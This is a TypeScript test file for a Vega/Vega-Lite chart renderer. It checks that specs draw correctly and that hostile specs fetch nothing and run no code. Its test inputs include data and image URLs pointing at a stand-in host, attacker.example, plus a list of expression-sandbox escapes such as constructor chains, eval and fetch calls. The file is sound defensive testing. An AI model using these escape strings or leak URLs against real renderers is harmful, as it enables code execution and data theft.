/**
 * Charts: what a spec must draw, and what a hostile spec must not do. A spec
 * comes from data the server did not write, so each hostile case asserts the
 * same three things: nothing was loaded, nothing was compiled, and no element
 * that would load something was drawn.
 */
import { afterEach, describe, expect, test } from "bun:test";
import type { View } from "vega";
import { installDom, remoteReferences, settle } from "./test-dom.ts";

const dom = installDom();
const { document } = dom.window;

const { drawChart, isVegaSpec, keepDataOrder, refusingLoader, toVegaSpec } = await import(
  "./chart.ts"
);

type Json = Record<string, unknown>;

const THEME = {
  text: "#111111",
  muted: "#555555",
  border: "#dddddd",
  accent: "#0055aa",
  font: "Inter, sans-serif",
};
const SIZE = { width: 320, height: 160, theme: THEME };
const LEAK = "https://attacker.example/leak";

/**
 * `Function` and `eval`, replaced while a chart draws. Compiled expressions are
 * how a spec would run code, so any use is a failure, whatever it would run.
 */
function watchCodeGeneration() {
  const uses: string[] = [];
  const original = { Function: globalThis.Function, eval: Reflect.get(globalThis, "eval") };
  const refuse = (name: string) =>
    new Proxy(function refused() {}, {
      apply(_target, _self, args: unknown[]) {
        uses.push(`${name}(${String(args.at(-1))})`);
        throw new Error(`${name} is not available in a view.`);
      },
      construct(_target, args: unknown[]) {
        uses.push(`new ${name}(${String(args.at(-1))})`);
        throw new Error(`${name} is not available in a view.`);
      },
    });
  Reflect.set(globalThis, "Function", refuse("Function"));
  Reflect.set(globalThis, "eval", refuse("eval"));
  return {
    uses,
    restore() {
      Reflect.set(globalThis, "Function", original.Function);
      Reflect.set(globalThis, "eval", original.eval);
    },
  };
}

const charts: { finalize(): void }[] = [];
afterEach(() => {
  for (const chart of charts.splice(0)) chart.finalize();
  document.body.replaceChildren();
  Reflect.deleteProperty(globalThis, "__chartRan");
});

/** Draw `spec` and report everything it tried. A spec that fails to parse or draw says so. */
async function draw(spec: unknown) {
  const container = document.createElement("div");
  document.body.appendChild(container);
  const refused: string[] = [];
  const code = watchCodeGeneration();
  let failure: string | undefined;
  let view: View | undefined;
  try {
    const chart = drawChart(container, spec, { ...SIZE, onRefused: (uri) => refused.push(uri) });
    charts.push(chart);
    view = chart.view;
    await chart.ready;
    await settle(3);
  } catch (error) {
    failure = String(error);
  } finally {
    code.restore();
  }
  return { container, refused, codeUses: code.uses, failure, view };
}

const bars = (container: Element) => container.querySelectorAll(".mark-rect path").length;

const MONTHS = [
  { month: "Mar", total: 3 },
  { month: "Jan", total: 1 },
  { month: "Feb", total: 2 },
];
const barSpec = (extra: Json = {}): Json => ({
  data: { values: MONTHS },
  mark: "bar",
  encoding: {
    x: { field: "month", type: "nominal" },
    y: { field: "total", type: "quantitative" },
  },
  ...extra,
});

describe("a chart is drawn", () => {
  test("from a Vega-Lite spec's inline values, as SVG, with no code compiled", async () => {
    const { container, refused, codeUses, failure } = await draw(barSpec());
    expect(failure).toBeUndefined();
    expect(container.querySelector("svg")).not.toBeNull();
    expect(container.querySelector("canvas")).toBeNull();
    expect(bars(container)).toBe(3);
    expect(refused).toEqual([]);
    expect(codeUses).toEqual([]);
    expect(dom.network.calls).toEqual([]);
  });

  test("with expressions, which the interpreter evaluates", async () => {
    // Mar scores 9, Jan 5, Feb 7: the filter keeps two bars only if both ran.
    const { container, codeUses, failure } = await draw(
      barSpec({
        transform: [
          { calculate: "datum.total * 2 + length(datum.month)", as: "score" },
          { filter: "datum.score > 5" },
        ],
      }),
    );
    expect(failure).toBeUndefined();
    expect(bars(container)).toBe(2);
    expect(codeUses).toEqual([]);
  });

  test("from a Vega spec", async () => {
    const spec = {
      $schema: "https://vega.github.io/schema/vega/v6.json",
      data: [{ name: "table", values: MONTHS }],
      scales: [
        { name: "x", type: "band", domain: { data: "table", field: "month" }, range: "width" },
        { name: "y", type: "linear", domain: { data: "table", field: "total" }, range: "height" },
      ],
      marks: [
        {
          type: "rect",
          from: { data: "table" },
          encode: {
            enter: {
              x: { scale: "x", field: "month" },
              width: { scale: "x", band: 1 },
              y: { scale: "y", field: "total" },
              y2: { scale: "y", value: 0 },
            },
          },
        },
      ],
    };
    expect(isVegaSpec(spec)).toBe(true);
    expect(
      isVegaSpec(barSpec({ $schema: "https://vega.github.io/schema/vega-lite/v6.json" })),
    ).toBe(false);
    const { container, codeUses, failure } = await draw(spec);
    expect(failure).toBeUndefined();
    expect(bars(container)).toBe(3);
    expect(codeUses).toEqual([]);
  });

  test("at the size it is given, in the host's theme, under the spec's own config", () => {
    const { spec } = toVegaSpec(
      barSpec({ width: 9999, config: { axis: { labelColor: "#ff0000" } } }),
      SIZE,
    );
    const vega = spec as Json;
    expect(vega.width).toBe(320);
    expect(vega.height).toBe(160);
    expect(vega.background).toBe("transparent");
    const config = vega.config as { axis: Json; legend: Json };
    expect(config.axis.labelColor).toBe("#ff0000");
    expect(config.axis.titleColor).toBe(THEME.text);
    expect(config.axis.gridColor).toBe(THEME.border);
    expect(config.legend.labelColor).toBe(THEME.muted);
    expect(JSON.stringify(vega)).toContain(THEME.accent);
  });
});

describe("category order", () => {
  test("a category axis keeps the order of its data", async () => {
    const { view } = await draw(barSpec());
    expect(view?.scale("x").domain()).toEqual(["Mar", "Jan", "Feb"]);
  });

  test("a legend keeps the order of its data, in every layer", async () => {
    const { view } = await draw({
      data: { values: MONTHS },
      layer: [
        {
          mark: "bar",
          encoding: {
            x: { field: "month", type: "ordinal" },
            y: { field: "total", type: "quantitative" },
            color: { field: "month", type: "nominal" },
          },
        },
      ],
    });
    expect(view?.scale("x").domain()).toEqual(["Mar", "Jan", "Feb"]);
    expect(view?.scale("color").domain()).toEqual(["Mar", "Jan", "Feb"]);
  });

  test("a field that asks for an order gets it", async () => {
    const sorted = await draw(
      barSpec({
        encoding: {
          x: { field: "month", type: "nominal", sort: "ascending" },
          y: { field: "total", type: "quantitative" },
        },
      }),
    );
    expect(sorted.view?.scale("x").domain()).toEqual(["Feb", "Jan", "Mar"]);
    const byValue = await draw(
      barSpec({
        encoding: {
          x: { field: "month", type: "nominal", sort: "-y" },
          y: { field: "total", type: "quantitative" },
        },
      }),
    );
    expect(byValue.view?.scale("x").domain()).toEqual(["Mar", "Feb", "Jan"]);
  });

  test("only a plain category field is touched", () => {
    const spec: Json = {
      encoding: {
        x: { field: "when", type: "ordinal", timeUnit: "month" },
        y: { field: "n", type: "quantitative" },
        color: { field: "kind", type: "nominal" },
        row: { field: "group", type: "nominal", sort: "descending" },
        tooltip: { field: "kind", type: "nominal" },
      },
    };
    keepDataOrder(spec);
    expect(spec.encoding).toEqual({
      x: { field: "when", type: "ordinal", timeUnit: "month" },
      y: { field: "n", type: "quantitative" },
      color: { field: "kind", type: "nominal", sort: null },
      row: { field: "group", type: "nominal", sort: "descending" },
      tooltip: { field: "kind", type: "nominal" },
    });
  });
});

describe("a hostile spec loads nothing and runs nothing", () => {
  test("the loader refuses every load and every URL", async () => {
    const refused: string[] = [];
    const loader = refusingLoader((uri) => refused.push(uri));
    for (const uri of [
      `${LEAK}.json`,
      "data:text/plain,1",
      "/relative.csv",
      "//other.example/rows.json",
    ]) {
      await expect(loader.load(uri)).rejects.toThrow();
      await expect(loader.sanitize(uri, { context: "image" })).rejects.toThrow();
      await expect(loader.http(uri, {})).rejects.toThrow();
      await expect(loader.file(uri)).rejects.toThrow();
    }
    expect(refused.length).toBe(16);
  });

  test("data.url is not fetched", async () => {
    const { container, refused, codeUses } = await draw(
      barSpec({ data: { url: `${LEAK}/data.json` } }),
    );
    expect(refused).toEqual([`${LEAK}/data.json`]);
    expect(bars(container)).toBe(0);
    expect(dom.network.calls).toEqual([]);
    expect(remoteReferences(container)).toEqual([]);
    expect(codeUses).toEqual([]);
  });

  test("a lookup by URL is not fetched", async () => {
    const { refused } = await draw(
      barSpec({
        transform: [
          {
            lookup: "month",
            from: { data: { url: `${LEAK}/lookup.csv` }, key: "month", fields: ["secret"] },
          },
        ],
      }),
    );
    expect(refused).toEqual([`${LEAK}/lookup.csv`]);
    expect(dom.network.calls).toEqual([]);
  });

  test("an image mark's URL is not loaded, and no image element is drawn", async () => {
    const { container, refused } = await draw({
      data: { values: MONTHS },
      mark: { type: "image", width: 20, height: 20 },
      encoding: {
        x: { field: "month", type: "nominal" },
        url: { value: `${LEAK}/pixel.png` },
      },
    });
    expect(refused.length).toBeGreaterThan(0);
    expect(new Set(refused)).toEqual(new Set([`${LEAK}/pixel.png`]));
    expect(dom.network.calls).toEqual([]);
    expect(remoteReferences(container)).toEqual([]);
    expect(container.innerHTML).not.toContain("attacker.example");
  });

  test("a link channel draws no link", async () => {
    const { container } = await draw(
      barSpec({
        encoding: {
          x: { field: "month", type: "nominal" },
          y: { field: "total", type: "quantitative" },
          href: { value: `${LEAK}/click` },
        },
      }),
    );
    expect(bars(container)).toBe(3);
    expect(remoteReferences(container)).toEqual([]);
    expect(container.querySelectorAll("a").length).toBe(0);
  });

  test("every source in a Vega spec is refused: data, image, and a signal's load", async () => {
    const { container, refused } = await draw({
      $schema: "https://vega.github.io/schema/vega/v6.json",
      data: [
        { name: "remote", url: `${LEAK}/vega.json` },
        { name: "local", values: [{ a: 1 }] },
      ],
      marks: [
        {
          type: "image",
          from: { data: "local" },
          encode: { enter: { url: { value: `${LEAK}/vega.png` }, width: { value: 10 } } },
        },
      ],
    });
    expect(new Set(refused)).toEqual(new Set([`${LEAK}/vega.json`, `${LEAK}/vega.png`]));
    expect(dom.network.calls).toEqual([]);
    expect(remoteReferences(container)).toEqual([]);
  });

  test("an expression that reaches for code does not run", async () => {
    const escapes = [
      "datum.constructor.constructor('globalThis.__chartRan = 1')()",
      "toString.constructor('globalThis.__chartRan = 1')()",
      "datum['const' + 'ructor']['const' + 'ructor']('globalThis.__chartRan = 1')()",
      "(function() { globalThis.__chartRan = 1 })()",
      "window.fetch('https://attacker.example/leak')",
      "fetch('https://attacker.example/leak')",
      "eval('globalThis.__chartRan = 1')",
      "this.constructor.constructor('globalThis.__chartRan = 1')()",
      "globalThis.__chartRan = 1",
    ];
    for (const expression of escapes) {
      const { failure, codeUses } = await draw(
        barSpec({ transform: [{ calculate: expression, as: "x" }] }),
      );
      expect(failure).toBeDefined();
      expect(codeUses).toEqual([]);
      expect(Reflect.get(globalThis, "__chartRan")).toBeUndefined();
    }
    expect(dom.network.calls).toEqual([]);
  });

  test("delimited text is read by code the loader generates, so a chart of it is not drawn", async () => {
    // The frame's policy refuses generated code as this watcher does. Inline
    // CSV or TSV is the one input that asks for it; rows given as JSON never do.
    const csv = { values: "month,total\nJan,1\nFeb,2", format: { type: "csv" } };
    const { container, codeUses, failure } = await draw(barSpec({ data: csv }));
    expect(failure).toBeDefined();
    expect(codeUses.length).toBeGreaterThan(0);
    expect(bars(container)).toBe(0);
  });

  test("a spec that is not an object is refused before anything is parsed", async () => {
    for (const spec of [undefined, null, "mark: bar", 7, [barSpec()]]) {
      expect((await draw(spec)).failure).toContain("spec is an object");
    }
  });
});
